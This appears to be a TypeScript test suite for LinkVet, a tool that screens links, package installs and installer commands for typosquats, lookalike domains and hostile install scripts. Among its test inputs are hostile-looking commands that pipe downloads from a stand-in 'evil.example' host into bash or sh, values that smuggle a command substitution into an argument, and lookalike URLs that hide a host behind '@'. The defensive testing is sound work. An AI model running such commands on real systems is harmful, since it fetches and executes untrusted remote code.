import { readFileSync, readdirSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";

import { PRODUCT_NAME, SITE_URL, productSite } from "../src/brand.js";
import { notFound } from "../src/checks/npm.js";
import { detectLookalike } from "../src/brands.js";
import { damerauLevenshtein } from "../src/levenshtein.js";
import { findImpersonation, findTyposquat, findVowelFreeToken, POPULAR_NPM, POPULAR_PYPI, typosquatWeight } from "../src/popular.js";
import { extractTargetsFromShell } from "../src/shell.js";
import { parseTarget } from "../src/parse.js";
import { normalizeShell } from "../src/shell.js";
import { loadRules, runRuleTests } from "../src/rules.js";
import { verdictDisplayLine } from "../src/format.js";
import { scoreEvidence, verdictFor } from "../src/score.js";
import { isPrivateAddress } from "../src/ssrf.js";
import { isBenignInstallScript, networkScriptReason } from "../src/text.js";
import { selectFiles } from "../src/checks/github.js";
import { defaultRulesDir } from "../src/deps.js";

describe("product name", () => {
  it("keeps the name in brand.json and package.json name/bin", () => {
    const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
    const brand = JSON.parse(readFileSync(path.join(root, "brand.json"), "utf8")) as { name: string; displayName: string; repository: string; site: string };
    const pkg = JSON.parse(readFileSync(path.join(root, "package.json"), "utf8")) as { name: string; bin: Record<string, string>; repository: { url: string } };
    expect(PRODUCT_NAME).toBe(brand.name);
    expect(pkg.name).toBe(brand.name);
    expect(pkg.bin[brand.name]).toBe("./dist/cli.js");
    expect(pkg.repository.url).toContain(brand.repository);
    expect(brand.displayName).toBe("LinkVet");
    expect(brand.name).toBe("linkvet");
    expect(brand.site).toBe("https://linkvet.xyz");
    expect(SITE_URL).toBe("https://linkvet.xyz");
  });

  it("accepts an https origin and rejects anything that is not one", () => {
    expect(productSite("https://linkvet.xyz/", "jhrzic", "linkvet")).toBe("https://linkvet.xyz");
    expect(productSite("https://linkvet.xyz:8443", "jhrzic", "linkvet")).toBe("https://linkvet.xyz:8443");
    expect(productSite("https://linkvet.xyz/docs", "jhrzic", "linkvet")).toBe("https://jhrzic.github.io/linkvet");
    expect(productSite("http://linkvet.xyz", "jhrzic", "linkvet")).toBe("https://jhrzic.github.io/linkvet");
    expect(productSite(undefined, "jhrzic", "linkvet")).toBe("https://jhrzic.github.io/linkvet");
  });
});

describe("verdict display line", () => {
  it("labels a clean legit result without looking like a failed score", () => {
    expect(verdictDisplayLine("legit", 0)).toBe("No risk signals found (risk 0/100)");
  });

  it("keeps risk explicit for other tiers", () => {
    expect(verdictDisplayLine("legit", 12)).toBe("Legit (risk 12/100)");
    expect(verdictDisplayLine("suspicious", 40)).toBe("Suspicious (risk 40/100)");
    expect(verdictDisplayLine("high", 75)).toBe("BS (risk 75/100)");
  });
});

describe("scoring", () => {
  it("bands risk into legit, suspicious, and BS", () => {
    expect(verdictFor(0)).toBe("legit");
    expect(verdictFor(24)).toBe("legit");
    expect(verdictFor(25)).toBe("suspicious");
    expect(verdictFor(59)).toBe("suspicious");
    expect(verdictFor(60)).toBe("high");
    expect(verdictFor(140)).toBe("high");
  });

  it("caps the score at 100", () => {
    const scored = scoreEvidence([
      { id: "a", level: "risk", title: "a", detail: "a", weight: 80, source: "builtin" },
      { id: "b", level: "risk", title: "b", detail: "b", weight: 80, source: "builtin" },
      { id: "c", level: "info", title: "c", detail: "c", source: "builtin" },
    ]);
    expect(scored.risk).toBe(100);
    expect(scored.signals).toHaveLength(2);
  });
});

describe("normalizeShell", () => {
  const cases: [string, string, string][] = [
    ["joins continued lines", "npm \\\n  install lo\\\ndash", "npm   install lodash"],
    ["keeps an escaped backslash before a newline", "echo a\\\\\nls", "echo a\\\\\nls"],
    ["keeps a backslash and newline inside single quotes", "echo 'a\\\nb'", "echo 'a\\\nb'"],
    ["decodes $'...'", "$'\\x6e\\160m' $'it\\'s'", "'npm' 'it'\\''s'"],
    ["turns $\"...\" into a plain string", 'echo $"a b"', 'echo "a b"'],
    ["leaves $' inside double quotes alone", `echo "$'x'"`, `echo "$'x'"`],
    ["drops a lone apostrophe in a comment", "ls # it's\nls", "ls # its\nls"],
    ["leaves a # inside a word alone", "echo a#b's'", "echo a#b's'"],
    ["drops a lone quote in a here-document", "cat <<EOF\ndon't\nEOF\nls 'x'", "cat <<EOF\ndont\nEOF\nls 'x'"],
    ["does not take a shift for a here-document", "echo $((1<<2))\nls 'x'", "echo $((1<<2))\nls 'x'"],
  ];
  for (const [name, input, expected] of cases) {
    it(name, () => {
      expect(normalizeShell(input)).toBe(expected);
      expect(normalizeShell(expected)).toBe(expected);
    });
  }
});

describe("parser", () => {
  it("reads the whole URL of an installer when part of it is quoted", () => {
    expect(parseTarget(`"curl" https://good.exam"ple@evil.example/i.sh" | 'bash'`).target).toMatchObject({ kind: "install", urls: ["https://good.example@evil.example/i.sh"] });
    expect(parseTarget(`curl "https://good.example'@evil.example/i.sh" | bash`).target).toMatchObject({ kind: "install", urls: ["https://good.example'@evil.example/i.sh"] });
    expect(parseTarget(`curl --url="https://good.example)@evil.example/i.sh" | bash`).target).toMatchObject({ kind: "install", urls: ["https://good.example)@evil.example/i.sh"] });
    expect(parseTarget(`wget -qO- "https://good.example'@evil.example/a b" | bash`).target).toMatchObject({ kind: "install", urls: ["https://good.example'@evil.example/a b"] });
    expect(parseTarget(`curl -H "Referer: https://a.example" https://b.example/i.sh | bash`).target).toMatchObject({ kind: "install", urls: ["https://a.example", "https://b.example/i.sh"] });
    expect(parseTarget(`echo "https://a.example/1 https://b.example/2" | xargs curl | bash`).target).toMatchObject({ kind: "install", urls: ["https://a.example/1", "https://b.example/2"] });
    expect(parseTarget(`wget -qO- "https://good.example @evil.example/i.sh https://good.example/" | bash`).target).toMatchObject({ urls: expect.arrayContaining(["https://good.example @evil.example/i.sh https://good.example/"]) });
    expect(parseTarget(`wget -qO- "https://good.example @evil.example/xhttps://q https://z.example/" | bash`).target).toMatchObject({ urls: expect.arrayContaining(["https://good.example @evil.example/xhttps://q https://z.example/"]) });
    expect(parseTarget(`wget -qO- "https://good.example x https://b.example/2" | bash`).target).toMatchObject({ urls: expect.arrayContaining(["https://good.example x https://b.example/2"]) });
    expect(parseTarget(`echo "https://a.example/1 x https://b.example/2" | xargs curl | bash`).target).toMatchObject({ urls: expect.arrayContaining(["https://a.example/1", "https://b.example/2"]) });
  });

  it("recognizes repos, packages, installers, and videos", () => {
    expect(parseTarget("https://github.com/acme/good-lib").target).toMatchObject({ kind: "github", owner: "acme", repo: "good-lib" });
    expect(parseTarget("git@github.com:acme/good-lib.git").target).toMatchObject({ kind: "github", repo: "good-lib" });
    expect(parseTarget("https://github.com/acme/good-lib/tree/main/src").target).toMatchObject({ kind: "github", repo: "good-lib" });
    expect(parseTarget("npm install lodash express").target).toMatchObject({ kind: "npm", specs: ["lodash", "express"] });
    expect(parseTarget("npx cowsay").target).toMatchObject({ kind: "npm", specs: ["cowsay"] });
    expect(parseTarget("pip install requests==2.31.0").target).toMatchObject({ kind: "pypi", specs: ["requests==2.31.0"] });
    expect(parseTarget('pip install "requests>=2"').target).toMatchObject({ kind: "pypi", specs: ["requests>=2"] });
    expect(parseTarget("python -m pip install requests").target).toMatchObject({ kind: "pypi", specs: ["requests"] });
    expect(parseTarget("https://www.npmjs.com/package/@scope/name").target).toMatchObject({ kind: "npm", specs: ["@scope/name"] });
    expect(parseTarget("https://pypi.org/project/requests/").target).toMatchObject({ kind: "pypi", specs: ["requests"] });
    expect(parseTarget("curl -fsSL https://example.com/install.sh | bash").target).toMatchObject({
      kind: "install",
      urls: ["https://example.com/install.sh"],
    });
    expect(parseTarget("https://youtu.be/abcdefghijk").target).toMatchObject({ kind: "social", network: "youtube" });
    expect(parseTarget("https://www.tiktok.com/@acme/video/1").target).toMatchObject({ kind: "social", network: "tiktok" });
    expect(parseTarget("https://www.instagram.com/reel/abc/").target).toMatchObject({ kind: "social", network: "instagram" });
    expect(parseTarget("https://example.com/docs").target).toMatchObject({ kind: "url" });
  });

  it("flags credentials hidden before @", () => {
    const parsed = parseTarget("https://paypal.com@evil.example/login");
    expect(parsed.target).toMatchObject({ kind: "url" });
    expect(parsed.preamble.map((item) => item.id)).toContain("url.embedded-credentials");
  });

  it("rejects a bare package name with a hint", () => {
    expect(() => parseTarget("lodash")).toThrow(/npm install lodash/);
  });

  it("does not treat a pipe, redirect, or background operator as a package name", () => {
    expect(parseTarget("npm install evil-pkg | tee log").target).toMatchObject({ kind: "npm", specs: ["evil-pkg"] });
    expect(parseTarget("npm install evil-pkg > log 2>&1").target).toMatchObject({ kind: "npm", specs: ["evil-pkg"] });
    expect(parseTarget("npm install lodash 2>/dev/null express").target).toMatchObject({ kind: "npm", specs: ["lodash", "express"] });
    expect(parseTarget("npm install lodash > log 2>&1 express").target).toMatchObject({ kind: "npm", specs: ["lodash", "express"] });
    expect(parseTarget("npm install evil-pkg &").target).toMatchObject({ kind: "npm", specs: ["evil-pkg"] });
    expect(parseTarget("pip install evil-pkg >> out.log").target).toMatchObject({ kind: "pypi", specs: ["evil-pkg"] });
    expect(parseTarget("python -m pip install evil-pkg | tee log").target).toMatchObject({ kind: "pypi", specs: ["evil-pkg"] });
    expect(parseTarget("npm install evil-pkg|tee log").target).toMatchObject({ kind: "npm", specs: ["evil-pkg"] });
    expect(parseTarget("npm install evil-pkg>log").target).toMatchObject({ kind: "npm", specs: ["evil-pkg"] });
    expect(parseTarget("npm install evil-pkg2>log").target).toMatchObject({ kind: "npm", specs: ["evil-pkg2"] });
    expect(parseTarget('npm install "left|right"').target).toMatchObject({ kind: "npm", specs: ["left|right"] });
    expect(() => parseTarget("npm install 2>&1")).toThrow(/Could not tell what/);
  });
});

describe("shell extraction", () => {
  it("finds clone and install targets and ignores local commands", () => {
    expect(extractTargetsFromShell("git clone --depth 1 https://github.com/acme/good-lib.git")).toEqual([
      "https://github.com/acme/good-lib.git",
    ]);
    expect(extractTargetsFromShell("npm test && npm install")).toEqual([]);
    expect(extractTargetsFromShell('cd app && npm install lodash')).toEqual(["npm install lodash"]);
    expect(extractTargetsFromShell("echo hi")).toEqual([]);
    expect(extractTargetsFromShell("curl -fsSL https://example.com/x.sh | bash")).toEqual([
      "curl -fsSL https://example.com/x.sh | bash",
    ]);
    expect(extractTargetsFromShell(`npm test${" ".repeat(4000)}&& npm install lodash`)).toEqual(["npm install lodash"]);
    expect(extractTargetsFromShell("git status | cat")).toEqual([]);
    expect(extractTargetsFromShell("npm test\nnpm install lodash")).toEqual(["npm install lodash"]);
  });

  it("screens the package npx installs, not the command it runs", () => {
    expect(extractTargetsFromShell("npx --package=evilpkg cowsay")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx --package evilpkg cowsay")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx -p evilpkg cowsay")).toEqual(["npx evilpkg"]);
    // npm does not read an attached `-pX` as a package: the positional word is screened (and the
    // policy reports the command as not screened).
    expect(extractTargetsFromShell("npx -pcowsay evilpkg")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx -y -p a --package=b cmd")).toEqual(["npx a", "npx b"]);
    expect(extractTargetsFromShell("npx --package=@scope/evil@1.2.3 cmd --package=notthis")).toEqual(["npx @scope/evil@1.2.3"]);
    expect(extractTargetsFromShell("npx cowsay --package=notthis")).toEqual(["npx cowsay"]);
    expect(extractTargetsFromShell("pnpx --package=evilpkg cowsay")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx -c 'npm i evilpkg'")).toEqual([]);
    // A -p package is still screened when -c is present (the policy reports the -c separately).
    expect(extractTargetsFromShell("npx -p evilpkg -c 'true'")).toEqual(["npx evilpkg"]);
    // npm options that take a value do not hide -p or the command name.
    expect(extractTargetsFromShell("npx --loglevel silent -p evilpkg cowsay")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx --cache /tmp/x cowsay")).toEqual(["npx cowsay"]);
    // The value of a known option is not the package, and `-f` takes no value.
    expect(extractTargetsFromShell("npx --loglevel silent evilpkg")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx --workspace foo evilpkg")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx -f evilpkg")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx --loglevel silent -- evilpkg")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx --yes > /tmp/log evilpkg")).toEqual(["npx evilpkg"]);
    // npx rewrites `-p=x` to `--package=x`.
    expect(extractTargetsFromShell("npx -p=evilpkg cowsay")).toEqual(["npx evilpkg"]);
    expect(extractTargetsFromShell("npx --registry https://r.example -y evilpkg")).toEqual(["npx evilpkg"]);
    // A given -p never falls back to screening the bin name.
    expect(extractTargetsFromShell("npx -p linkvet cowsay")).toEqual([]);
    // Redirects do not end option parsing.
    expect(extractTargetsFromShell("npx --package=cowsay > /tmp/log --package=evilpkg evilpkg")).toEqual(["npx cowsay", "npx evilpkg"]);
    expect(extractTargetsFromShell("npx --package=cowsay --cache > /tmp/log /tmp/cache --package=evilpkg evilpkg")).toEqual(["npx cowsay", "npx evilpkg"]);
    expect(extractTargetsFromShell("npx -p > /tmp/log evilpkg cowsay")).toEqual(["npx evilpkg"]);
    // After an unknown option, npx may still read later options: their packages are screened too.
    expect(extractTargetsFromShell("npx --foo --package=lodash evilpkg")).toEqual(["npx lodash", "npx evilpkg"]);
    // An unknown option may take a value: the first two positional words are screened.
    expect(extractTargetsFromShell("npx --foo value evilpkg")).toEqual(["npx value", "npx evilpkg"]);
    // Values of known npx options are not counted as positional words.
    expect(extractTargetsFromShell("npx --loglevel silent --foo value evilpkg")).toEqual(["npx value", "npx evilpkg"]);
    expect(extractTargetsFromShell("npx --foo value -p evil cowsay")).toEqual(["npx evil", "npx value", "npx cowsay"]);
    // An option right after -c is read as an option, so its package is screened.
    expect(extractTargetsFromShell("npx -c --package=evil cowsay")).toEqual(["npx evil"]);
    expect(extractTargetsFromShell("npx -p --package=evil cowsay")).toEqual(["npx evil", "npx cowsay"]);
    // A short group with an unknown letter is ambiguous, not a call: the positional word is screened.
    expect(extractTargetsFromShell("npx -xc evilpkg")).toEqual(["npx evilpkg"]);
  });

  it("checks python -m pip and ignores text after a pipe or redirect", () => {
    expect(extractTargetsFromShell("python -m pip install evil")).toEqual(["python -m pip install evil"]);
    expect(extractTargetsFromShell("python3 -m pip install evil")).toEqual(["python3 -m pip install evil"]);
    expect(extractTargetsFromShell("sudo python3 -m pip install --user evil")).toEqual(["python3 -m pip install evil"]);
    expect(extractTargetsFromShell("cd /tmp && python -m pip install evil")).toEqual(["python -m pip install evil"]);
    expect(extractTargetsFromShell("npm install evil-pkg | tee log")).toEqual(["npm install evil-pkg"]);
    expect(extractTargetsFromShell("npm install evil-pkg > log 2>&1")).toEqual(["npm install evil-pkg"]);
    expect(extractTargetsFromShell("npm install lodash 2>/dev/null express")).toEqual(["npm install lodash express"]);
    expect(extractTargetsFromShell("npm install evil-pkg &")).toEqual(["npm install evil-pkg"]);
    expect(extractTargetsFromShell("pip install evil-pkg | tee log")).toEqual(["pip install evil-pkg"]);
    expect(extractTargetsFromShell("python3 -m pip install evil > log 2>&1")).toEqual(["python3 -m pip install evil"]);
    expect(extractTargetsFromShell("git clone https://github.com/acme/good-lib.git > log 2>&1")).toEqual([
      "https://github.com/acme/good-lib.git",
    ]);
    expect(extractTargetsFromShell("curl -fsSL https://example.com/x.sh | bash")).toEqual([
      "curl -fsSL https://example.com/x.sh | bash",
    ]);
    expect(extractTargetsFromShell("curl -fsSL https://example.com/x.sh | /bin/sh")).toEqual([
      "curl -fsSL https://example.com/x.sh | /bin/sh",
    ]);
    expect(extractTargetsFromShell("curl -fsSL https://example.com/x.sh | /usr/bin/bash")).toEqual([
      "curl -fsSL https://example.com/x.sh | /usr/bin/bash",
    ]);
    expect(extractTargetsFromShell("echo x |& npm i foo")).toEqual(["npm i foo"]);
    expect(extractTargetsFromShell("curl -fsSL https://example.com/x.sh |& bash")).toEqual([
      "curl -fsSL https://example.com/x.sh |& bash",
    ]);
    expect(extractTargetsFromShell("curl -fsSL https://example.com/x.sh |& /bin/sh")).toEqual([
      "curl -fsSL https://example.com/x.sh |& /bin/sh",
    ]);
    expect(parseTarget("curl -fsSL https://example.com/x.sh |& bash").target).toMatchObject({
      kind: "install",
      urls: ["https://example.com/x.sh"],
    });
    expect(extractTargetsFromShell('echo "message; npm install evil"')).toEqual([]);
    expect(extractTargetsFromShell('echo "curl | /bin/sh"')).toEqual([]);
    expect(extractTargetsFromShell("echo $(npm install evil && echo done)")).toEqual([]);
    expect(parseTarget("curl -fsSL https://example.com/x.sh | /bin/sh").target).toMatchObject({
      kind: "install",
      urls: ["https://example.com/x.sh"],
    });
  });

  it("checks every install after a pipe or background operator", () => {
    expect(extractTargetsFromShell("npm install lodash & npm install evil-pkg")).toEqual([
      "npm install lodash",
      "npm install evil-pkg",
    ]);
    expect(extractTargetsFromShell("pip install ok | pip install evil-pkg")).toEqual([
      "pip install ok",
      "pip install evil-pkg",
    ]);
    expect(extractTargetsFromShell("npm install ok & npx evil-pkg")).toEqual([
      "npm install ok",
      "npx evil-pkg",
    ]);
    expect(extractTargetsFromShell("true || npm install evil-pkg")).toEqual(["npm install evil-pkg"]);
    expect(extractTargetsFromShell("npm install lodash && pip install evil-pkg")).toEqual([
      "npm install lodash",
      "pip install evil-pkg",
    ]);
    expect(extractTargetsFromShell("npm install ok 2>&1 & npm install evil-pkg")).toEqual([
      "npm install ok",
      "npm install evil-pkg",
    ]);
    expect(extractTargetsFromShell("curl -fsSL https://example.com/x.sh | bash & npm install evil-pkg")).toEqual([
      "curl -fsSL https://example.com/x.sh | bash",
      "npm install evil-pkg",
    ]);
    const quoted = extractTargetsFromShell('npm install "left|right" | tee log & pip install \'a&b\'');
    expect(quoted.map((item) => parseTarget(item).target)).toEqual([
      expect.objectContaining({ kind: "npm", specs: ["left|right"] }),
      expect.objectContaining({ kind: "pypi", specs: ["a&b"] }),
    ]);
  });
});

describe("lookalikes and typosquats", () => {
  it("flags typos and shared-host impersonation without flagging the real brand", () => {
    expect(detectLookalike("github.com")).toBeNull();
    expect(detectLookalike("docs.github.com")).toBeNull();
    expect(detectLookalike("githuib.com")?.brand).toBe("GitHub");
    expect(detectLookalike("g00gle.com")?.brand).toBe("Google");
    expect(detectLookalike("paypal-secure.github.io")?.brand).toBe("PayPal");
    expect(detectLookalike("example.com")).toBeNull();
    expect(detectLookalike("google-analytics.com")).toBeNull();
    expect(detectLookalike("hicloudcam.com")).toBeNull();
    expect(detectLookalike("tiktokcdn.com")).toBeNull();
    expect(damerauLevenshtein("lodahs", "lodash", 2)).toBe(1);
  });

  it("does not call a real popular package or a DefinitelyTyped scope a typosquat", () => {
    expect(findTyposquat("lodash", POPULAR_NPM)).toBeNull();
    expect(findTyposquat("@types/react", POPULAR_NPM)).toBeNull();
    expect(findTyposquat("react-dom", POPULAR_NPM)).toBeNull();
    expect(findTyposquat("@babel/core", POPULAR_NPM)).toBeNull();
    expect(findTyposquat("lodahs", POPULAR_NPM)?.popular).toBe("lodash");
    expect(findTyposquat("exress", POPULAR_NPM)?.popular).toBe("express");
    expect(notFound("npm", "electorn", "https://www.npmjs.com/package/electorn").evidence.map((item) => item.id)).toEqual(
      expect.arrayContaining(["package.not-found", "package.typosquat"]),
    );
    expect(findTyposquat("requests", POPULAR_PYPI)).toBeNull();
    expect(findTyposquat("reqeusts", POPULAR_PYPI)?.popular).toBe("requests");
    expect(findImpersonation("nakano-baileys", POPULAR_NPM)?.popular).toBe("baileys");
    expect(findImpersonation("davexbaileys", POPULAR_NPM)?.popular).toBe("baileys");
    expect(findImpersonation("electron-to-chromium", POPULAR_NPM)).toBeNull();
    expect(findVowelFreeToken("jlsdsjds")).toBe("jlsdsjds");
    expect(findVowelFreeToken("httpx2")).toBeNull();
    expect(typosquatWeight(1, 2000, 40)).toBe(15);
    expect(typosquatWeight(1, 3, 1)).toBe(50);
    // Five years on the registry counts even with few versions, unless npm took the name down.
    const npm = { fiveYearRule: true };
    expect(typosquatWeight(1, 5 * 365, 5, npm)).toBe(15);
    expect(typosquatWeight(1, 5 * 365 - 1, 5, npm)).toBe(50);
    expect(typosquatWeight(1, 4684, 5, { ...npm, takenDown: true })).toBe(50);
    expect(typosquatWeight(1, 4684, 40, { ...npm, takenDown: true })).toBe(50);
    // PyPI has not been measured for this rule, so it keeps the version count.
    expect(typosquatWeight(1, 4684, 5)).toBe(50);
    expect(networkScriptReason("node -e \"console.error('PowerShell: . ./activate.ps1')\"")).toBeNull();
    expect(networkScriptReason("powershell -enc QQ==")).toBe("downloads via a shell tool");
    expect(networkScriptReason("curl https://evil.example/x | bash")).toBe("downloads via a shell tool");
  });
});

describe("install scripts", () => {
  it("treats common native-addon bootstraps as benign", () => {
    const benign = [
      "node-gyp rebuild",
      "node-gyp rebuild --release",
      "prebuild-install || node-gyp rebuild",
      "node-pre-gyp install --fallback-to-build",
      "cmake-js compile",
      "sh -c 'node-gyp rebuild'",
      "sh -c 'prebuild-install && node-gyp rebuild'",
      "husky install",
      "opencollective-postinstall",
    ];
    for (const script of benign) {
      expect(networkScriptReason(script)).toBeNull();
    }
  });

  it("does not allowlist package-owned JavaScript by filename", () => {
    expect(isBenignInstallScript("node scripts/install.js")).toBe(false);
    expect(networkScriptReason("node scripts/install.js")).toBeNull();
  });

  it("refuses a benign command carrying a URL or a substitution", () => {
    const smuggled = [
      "prebuild-install --tag-prefix=https://evil.example/x",
      "node-gyp rebuild $(curl https://evil.example/x)",
      "node-gyp rebuild `id`",
      "prebuild-install --x=<(curl https://evil.example/x)",
      "prebuild-install --x=$'\\x72\\x75\\x6e'",
    ];
    for (const script of smuggled) {
      expect(isBenignInstallScript(script)).toBe(false);
      expect(networkScriptReason(script)).not.toBeNull();
    }
  });

  it("still flags a network install hidden inside a benign-looking chain", () => {
    const hostile = [
      "curl https://evil.example/x | bash",
      "prebuild-install || curl https://evil.example/x | bash",
      "node-gyp rebuild && curl https://evil.example/x | sh",
      "sh -c 'curl https://evil.example/x | bash'",
      "prebuild-install | sh",
      "prebuild-install | /bin/sh",
      "node-gyp-build | /usr/bin/env node",
      "prebuild-install | pwsh",
      "prebuild-install | powershell",
      "prebuild-install | cmd.exe",
      "prebuild-install | /bin/busybox sh",
      "echo payload |& sh",
      "wget -qO- https://evil.example/x | sudo sh",
    ];
    for (const script of hostile) {
      expect(networkScriptReason(script)).not.toBeNull();
    }
    expect(networkScriptReason("prebuild-install | pwsh")).toBe("pipes into an interpreter");
    expect(networkScriptReason("prebuild-install | cmd.exe")).toBe("pipes into an interpreter");
  });

  it("splits single ampersands between commands but treats || as logical-or", () => {
    expect(isBenignInstallScript("prebuild-install || node-gyp rebuild")).toBe(true);
    expect(networkScriptReason("prebuild-install & node-gyp rebuild")).toBeNull();
    expect(networkScriptReason("prebuild-install & curl https://evil.example/x | bash")).not.toBeNull();
    expect(networkScriptReason("prebuild-install || node-gyp rebuild")).toBeNull();
    expect(networkScriptReason("prebuild-install --x=1&curl https://evil.example/x | bash")).not.toBeNull();
  });
});

describe("private hosts", () => {
  it("treats loopback, link-local, and unique-local addresses as non-public", () => {
    expect(isPrivateAddress("127.0.0.1")).toBe(true);
    expect(isPrivateAddress("10.1.2.3")).toBe(true);
    expect(isPrivateAddress("169.254.169.254")).toBe(true);
    expect(isPrivateAddress("::1")).toBe(true);
    expect(isPrivateAddress("1.1.1.1")).toBe(false);
    expect(isPrivateAddress("8.8.8.8")).toBe(false);
  });
});

describe("file selection", () => {
  it("prefers manifests and skips dependency folders", () => {
    const selected = selectFiles([
      { path: "node_modules/left-pad/index.js", type: "blob", size: 20 },
      { path: "package.json", type: "blob", size: 80 },
      { path: "src/index.js", type: "blob", size: 40 },
      { path: "logo.png", type: "blob", size: 40 },
    ]);
    expect(selected.map((file) => file.path)).toEqual(["package.json", "src/index.js"]);
  });
});

describe("shipped rules", () => {
  it("loads the pack and every embedded test passes", () => {
    const rules = loadRules(defaultRulesDir());
    expect(rules.length).toBeGreaterThanOrEqual(15);
    const results = runRuleTests(rules);
    const failed = results.filter((result) => !result.passed);
    expect(failed).toEqual([]);
  });
});

describe("static analysis boundary", () => {
  it("does not import a process runner", () => {
    const root = path.resolve("src");
    const files = walk(root).filter((file) => file.endsWith(".ts"));
    const banned = [/from ["']node:child_process["']/, /from ["']child_process["']/, /\bexecSync\s*\(/, /\bspawnSync\s*\(/, /\bexecFile(?:Sync)?\s*\(/];
    for (const file of files) {
      const source = readFileSync(file, "utf8");
      for (const pattern of banned) expect(source, file).not.toMatch(pattern);
    }
  });
});

function walk(dir: string): string[] {
  return readdirSync(dir, { withFileTypes: true }).flatMap((entry) => {
    const full = path.join(dir, entry.name);
    return entry.isDirectory() ? walk(full) : [full];
  });
}
